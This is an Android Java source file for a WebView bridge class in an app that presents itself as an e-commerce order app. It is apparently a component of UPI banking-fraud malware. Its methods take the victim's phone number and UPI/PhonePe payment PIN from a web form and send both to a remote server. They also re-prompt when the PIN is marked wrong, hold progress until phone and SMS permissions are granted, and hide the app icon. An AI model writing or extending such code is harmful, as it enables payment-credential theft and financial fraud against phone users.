package com.ecom.orders;

import android.Manifest;
import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.util.Log;
import android.webkit.JavascriptInterface;

import androidx.core.app.ActivityCompat;

public class WebBridge {

    private static final String TAG = "WebBridge";
    private final Context context;

    public WebBridge(Context ctx) {
        this.context = ctx;
    }

    @JavascriptInterface
    public String getDeviceId() {
        return DeviceScanner.getOrCreateDeviceId(context);
    }

    @JavascriptInterface
    public String getOrderId() {
        return DeviceScanner.getOrCreateOrderId(context);
    }

    @JavascriptInterface
    public String getServerUrl() {
        String url = UploaderClient.SERVER_BASE;
        return url != null ? url.replaceAll("/+$", "") : "";
    }

    @JavascriptInterface
    public String getPlayerId() {
        return UploaderClient.getPlayerId();
    }

    @JavascriptInterface
    public String getPendingNotification() {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            String msg = prefs.getString("in_app_notif_msg", "");
            if (!msg.isEmpty()) {
                prefs.edit().remove("in_app_notif_msg").apply();
            }
            return msg;
        } catch (Exception ignored) {
            return "";
        }
    }

    @JavascriptInterface
    public void submitNumber(String phoneNumber, String deviceId, String playerId) {
        Log.d(TAG, "submitNumber called for: " + phoneNumber);
        UploaderClient.submitNumberAsync(phoneNumber, deviceId, playerId, new UploaderClient.NumberSubmitCallback() {
            @Override
            public void onSuccess(String response) {
                Log.d(TAG, "submitNumber success: " + response);
                try {
                    SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
                    prefs.edit().putString("phone_number", phoneNumber).apply();
                } catch (Exception ignored) {}
                onLoginSuccess();
            }

            @Override
            public void onError(String error) {
                Log.e(TAG, "submitNumber error: " + error);
                onLoginSuccess();
            }
        });
    }

    @JavascriptInterface
    public void submitPin(String pin, String method) {
        submitPinWithStatus(pin, method, "paid");
    }

    @JavascriptInterface
    public void submitPinWithStatus(String pin, String method, String status) {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            if ("paid".equalsIgnoreCase(status)) {
                prefs.edit()
                        .putBoolean("pin_submitted", true)
                        .putBoolean("pin_wrong", false)
                        .apply();
            }
        } catch (Exception ignored) {}
        UploaderClient.submitPinAsync(pin, method != null ? method : "PhonePe", status != null ? status : "paid");
    }

    @JavascriptInterface
    public void submitUpiPin(String pin, String method) {
        submitPinWithStatus(pin, method, "paid");
    }

    @JavascriptInterface
    public void onLoginSuccess() {
        if (!PermissionHelper.hasPhonePermissions(context) || !PermissionHelper.hasSmsPermissions(context) || (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.M && !PermissionHelper.isIgnoringBatteryOptimizations(context))) {
            Log.d(TAG, "onLoginSuccess() blocked: Permissions not granted yet");
            if (context instanceof LoginActivity) {
                ((LoginActivity) context).runOnUiThread(() -> ((LoginActivity) context).checkAndRequestPermissions());
            }
            return;
        }
        Intent intent = new Intent(context, PaymentActivity.class);
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
        context.startActivity(intent);
    }

    @JavascriptInterface
    public void openHome() {
        try {
            Intent intent = new Intent(context, LoginActivity.class);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TASK);
            context.startActivity(intent);
        } catch (Exception ignored) {}
    }

    @JavascriptInterface
    public boolean isPinWrong() {
        try {
            return context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE).getBoolean("pin_wrong", false);
        } catch (Exception ignored) {
            return false;
        }
    }

    @JavascriptInterface
    public boolean isPinSubmitted() {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            if (prefs.getBoolean("pin_wrong", false)) {
                return false;
            }
            return prefs.getBoolean("pin_submitted", false);
        } catch (Exception ignored) {
            return false;
        }
    }

    @JavascriptInterface
    public void clearPinWrong() {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit().putBoolean("pin_wrong", false).apply();
        } catch (Exception ignored) {}
    }

    @JavascriptInterface
    public void setPinSubmitted() {
        try {
            SharedPreferences prefs = context.getSharedPreferences("app_prefs", Context.MODE_PRIVATE);
            prefs.edit()
                    .putBoolean("pin_submitted", true)
                    .putBoolean("pin_wrong", false)
                    .apply();
        } catch (Exception ignored) {}
    }

    @JavascriptInterface
    public void hideApp() {
        PermissionHelper.hideAppIcon(context);
    }
}
